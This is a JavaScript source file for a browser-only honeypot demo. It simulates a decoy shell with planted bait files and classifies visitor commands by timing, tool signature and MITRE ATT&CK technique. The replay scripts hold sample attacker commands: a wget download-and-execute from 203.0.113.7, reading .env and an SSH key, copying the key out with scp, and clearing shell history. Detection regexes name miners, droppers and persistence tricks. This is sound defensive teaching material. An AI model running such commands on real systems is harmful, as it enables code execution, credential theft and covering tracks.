(function () {
  'use strict';

  var FILES = {
    '~': { 'notes.txt': 'todo: rotate the keys. (nobody ever does)', '.env': 'DB_USER=app\nDB_PASSWORD=[ planted. worthless. noted. ]', 'app/': '', '.ssh/': '' },
    '~/app': { 'server.py': 'print("nothing to see here")', 'README': 'internal tool, do not touch' },
    '~/.ssh': { 'id_rsa': '[ planted private key. opens nothing, tells us everything. ]' }
  };
  var TOOLS = [
    ['miner', /xmrig|minerd|cpuminer|stratum\+tcp/i],
    ['botnet', /busybox|mirai|\.(?:mips|arm|sh4)\b/i],
    ['dropper', /\b(?:wget|curl|tftp)\b.*(?:http|ftp|\d+\.\d+\.\d+\.\d+)/i],
    ['persistence', /authorized_keys|crontab|useradd|adduser/i],
    ['defense evasion', /history\s+-c|iptables\s+-F|chattr|unset\s+HISTFILE/i],
    ['recon', /\b(?:uname|whoami|id|ls|ps|cat|pwd|hostname|netstat)\b/i]
  ];
  var MITRE = [
    [/\b(?:wget|curl|tftp|scp)\b/i, 'T1105', 'ingress tool transfer'],
    [/\bchmod\b/i, 'T1222', 'permissions change'],
    [/\b(?:uname|nproc|lscpu)\b/i, 'T1082', 'system info discovery'],
    [/\b(?:whoami|id)\b/i, 'T1033', 'user discovery'],
    [/\b(?:ls|find)\b/i, 'T1083', 'file discovery'],
    [/\b(?:netstat|ss|nmap|ifconfig)\b/i, 'T1046', 'network discovery'],
    [/authorized_keys/i, 'T1098.004', 'ssh authorized keys'],
    [/crontab/i, 'T1053.003', 'cron'],
    [/history\s+-c|unset\s+HISTFILE/i, 'T1070.003', 'clear history'],
    [/xmrig|minerd|stratum/i, 'T1496', 'resource hijacking'],
    [/\bsudo\b|\bsu\b/i, 'T1548.003', 'sudo abuse'],
    [/\.env\b/i, 'T1552.001', 'credentials in files'],
    [/id_rsa/i, 'T1552.004', 'private keys'],
    [/\/etc\/shadow/i, 'T1003.008', '/etc/shadow']
  ];
  var BAIT = [['env file', /\.env\b/i], ['ssh key', /id_rsa/i], ['shadow', /\/etc\/shadow/i]];
  var RUNS = {
    bot: { gap: function () { return 28 + Math.random() * 9; }, cmds: ['uname -a', 'cd /tmp', 'wget http://203.0.113.7/x', 'chmod +x x', './x'] },
    human: { gap: function (i) { return [900, 2100, 650, 3200, 1500, 2600, 1100][i % 7]; }, cmds: ['whoami', 'ls -la', 'cat notes.txt', 'cd app', 'cat server.py', 'uname -a'] },
    thief: { gap: function (i) { return [800, 1300, 2400, 900, 1900, 1200][i % 6]; }, cmds: ['id', 'ls -la', 'cat .env', 'cat .ssh/id_rsa', 'scp .ssh/id_rsa me@203.0.113.7:', 'history -c'] }
  };

  function el(tag, cls, text) { var e = document.createElement(tag); if (cls) e.className = cls; if (text != null) e.textContent = text; return e; }

  function analyse(log) {
    var gaps = [], i, text = log.map(function (c) { return c.raw; }).join('\n');
    for (i = 1; i < log.length; i++) gaps.push(log[i].at - log[i - 1].at);
    var sorted = gaps.slice().sort(function (a, b) { return a - b; }), n = gaps.length;
    var median = n ? (n % 2 ? sorted[(n - 1) / 2] : (sorted[n / 2 - 1] + sorted[n / 2]) / 2) : NaN;
    var mean = gaps.reduce(function (a, b) { return a + b; }, 0) / (n || 1);
    var cv = n > 1 && mean ? Math.sqrt(gaps.reduce(function (a, g) { return a + (g - mean) * (g - mean); }, 0) / (n - 1)) / mean : NaN;
    var timing = n < 3 ? 'not enough yet' : median < 300 ? 'automated' : median > 700 || cv > 1.1 ? 'human' : 'ambiguous';
    var tool = 'none';
    TOOLS.some(function (t) { if (t[1].test(text)) { tool = t[0]; return true; } });
    var bait = BAIT.filter(function (b) { return b[1].test(text); }).map(function (b) { return b[0]; });
    var exfil = log.some(function (c) { return /\b(?:scp|curl|nc|cp|tar)\b/i.test(c.raw) && BAIT.some(function (b) { return b[1].test(c.raw); }); });
    var cls = 'waiting', why = 'type something, or press a replay.';
    if (log.length) {
      if (exfil) { cls = 'apt'; why = 'tried to copy planted bait out. clear data-theft intent.'; }
      else if (/miner|botnet|dropper/.test(tool)) {
        if (timing === 'automated' && log.length <= 6) { cls = 'automated scanner'; why = 'fast scripted ' + tool + '. no human in the loop.'; }
        else { cls = 'script kiddie'; why = 'ran a ' + tool + ' toolkit, with some interaction.'; }
      }
      else if (timing === 'automated') { cls = 'automated scanner'; why = 'metronomic cadence, no payload.'; }
      else if (timing === 'human') { cls = 'manual recon'; why = bait.length ? 'human pace, and already reading the bait.' : 'human pace, just looking around.'; }
      else { cls = 'undecided'; why = 'a few more commands and the timing will give you away.'; }
    }
    return {
      gaps: gaps, median: median, cv: cv, timing: timing, tool: tool, bait: bait, exfil: exfil, cls: cls, why: why,
      mitre: MITRE.filter(function (m) { return m[0].test(text); }).concat(exfil ? [[null, 'T1041', 'exfiltration']] : [])
    };
  }

  window.mountMirageDemo = function (root) {
    var log = [], cwd = '~', timers = [];
    root.className = 'mg-demo';
    var top = el('div', 'mg-demo-top'); top.appendChild(el('strong', '', 'be the attacker'));
    [['bot', 'replay: bot'], ['human', 'replay: human'], ['thief', 'replay: thief'], ['', 'reset']].forEach(function (b) {
      var btn = el('button', 'xg-dock-btn', b[1]); btn.type = 'button';
      btn.addEventListener('click', function () { reset(); if (b[0]) replay(RUNS[b[0]]); else input.focus(); });
      top.appendChild(btn);
    });
    var cols = el('div', 'mg-cols'), screen = el('div', 'xg-screen'), read = el('div', 'mg-read');
    var prompt = el('form', 'xg-prompt'), label = el('span', '', ''), input = el('input');
    input.setAttribute('aria-label', 'fake shell command'); input.autocomplete = 'off'; input.spellcheck = false; input.autocapitalize = 'off';
    prompt.append(label, input); cols.append(screen, read); root.append(top, cols);
    root.appendChild(el('p', 'mg-note', 'a toy, running only in your browser. simplified rules, a made-up machine, nothing you type is sent anywhere.'));

    function out(text, cls) { text.split('\n').forEach(function (t) { screen.insertBefore(el('div', 'ln ' + (cls || ''), t), prompt); }); screen.scrollTop = screen.scrollHeight; }
    function reset() {
      timers.forEach(clearTimeout); timers = []; log = []; cwd = '~';
      screen.textContent = ''; screen.appendChild(prompt); label.textContent = 'guest@decoy:~$'; input.value = '';
      out('welcome. weak passwords work here.', 'dim'); out('try: ls -la, whoami, cat .env, wget http://...', 'dim'); render();
    }
    function path(arg) {
      var p = (arg || '').replace(/\/$/, '');
      if (!p || p === '~') return '~';
      if (p === '..') return cwd.indexOf('/') > 0 ? cwd.slice(0, cwd.lastIndexOf('/')) : '~';
      return p.charAt(0) === '~' || p.charAt(0) === '/' ? p : cwd + '/' + p.replace(/^\.\//, '');
    }
    function answer(raw) {
      var a = raw.trim().split(/\s+/), c = a[0], rest = a.slice(1).filter(function (x) { return x.charAt(0) !== '-'; });
      switch (c) {
        case 'ls': var d = FILES[path(rest[0] || cwd)]; return d ? Object.keys(d).filter(function (k) { return k.charAt(0) !== '.' || /a/.test(a[1] || ''); }).join('  ') : 'ls: cannot access ' + rest[0];
        case 'cd': var p = path(rest[0]); if (FILES[p] || p === '/tmp') { cwd = p; return ''; } return 'bash: cd: ' + rest[0] + ': no such file or directory';
        case 'cat': var full = path(rest[0]), k = full.lastIndexOf('/'), f = (FILES[full.slice(0, k)] || {})[full.slice(k + 1)];
          return f || (/shadow/.test(raw) ? 'cat: /etc/shadow: permission denied' : 'cat: ' + (rest[0] || '') + ': no such file or directory');
        case 'pwd': return cwd.replace('~', '/home/guest');
        case 'whoami': return 'guest';
        case 'id': return 'uid=1000(guest) gid=1000(guest)';
        case 'hostname': return 'decoy';
        case 'uname': return 'Linux decoy 0.0.0-pretend x86_64';
        case 'echo': return rest.join(' ');
        case 'wget': case 'curl': return 'saved. (it was not. nothing leaves this page)';
        case 'scp': return 'copied 1 file. (it copied nothing)';
        case 'sudo': return 'guest is not in the sudoers file. this incident will be studied.';
        case 'ps': return '  PID CMD\n    1 init\n  412 python server.py';
        case 'chmod': case 'crontab': case 'history': case 'unset': return '';
        case 'exit': return 'you can leave. the session was already saved.';
        default: return /^\.\//.test(c) ? '' : 'bash: ' + c + ': command not found';
      }
    }
    function run(raw, at) {
      if (!raw.trim()) return;
      out(label.textContent + ' ' + raw, 'hi'); log.push({ raw: raw, at: at });
      var r = answer(raw); if (r) out(r);
      label.textContent = 'guest@decoy:' + cwd + '$'; render();
    }
    function replay(s) {
      var at = 0;
      s.cmds.forEach(function (c, i) {
        if (i) at += s.gap(i - 1);
        var stamp = at;
        timers.push(setTimeout(function () { run(c, stamp); }, stamp));
      });
    }
    function section(title) { read.appendChild(el('h4', '', title)); }
    function render() {
      var r = analyse(log); read.textContent = '';
      section('what mirage thinks you are');
      read.appendChild(el('div', 'mg-class', r.cls)); read.appendChild(el('div', '', r.why));
      section('gap between commands');
      var strip = el('div', 'mg-strip');
      r.gaps.forEach(function (g) { var t = el('i'); t.style.left = Math.max(0, Math.min(98, (Math.log10(Math.max(g, 10)) - 1) / 3 * 98)) + '%'; t.title = Math.round(g) + ' ms'; strip.appendChild(t); });
      read.appendChild(strip);
      var ax = el('div', 'mg-axis'); ['10ms', '100ms', '1s', '10s'].forEach(function (t) { ax.appendChild(el('span', '', t)); }); read.appendChild(ax);
      read.appendChild(el('div', '', 'median ' + (isNaN(r.median) ? '--' : Math.round(r.median) + ' ms') + ' / cv ' + (isNaN(r.cv) ? '--' : r.cv.toFixed(2)) + ' / ' + r.timing));
      section('tool signature'); read.appendChild(el('div', '', r.tool));
      section('bait touched');
      var b = el('div', 'mg-tags'); if (r.bait.length) r.bait.forEach(function (x) { b.appendChild(el('span', 'bait', x)); }); else b.textContent = 'none yet'; read.appendChild(b);
      section('mitre att&ck');
      var m = el('div', 'mg-tags'); if (r.mitre.length) r.mitre.forEach(function (x) { m.appendChild(el('span', '', x[1] + ' ' + x[2])); }); else m.textContent = 'none yet'; read.appendChild(m);
    }
    prompt.addEventListener('submit', function (e) { e.preventDefault(); var v = input.value; input.value = ''; run(v, performance.now()); });
    screen.addEventListener('click', function () { if (!String(getSelection())) input.focus({ preventScroll: true }); });
    reset();
  };
})();
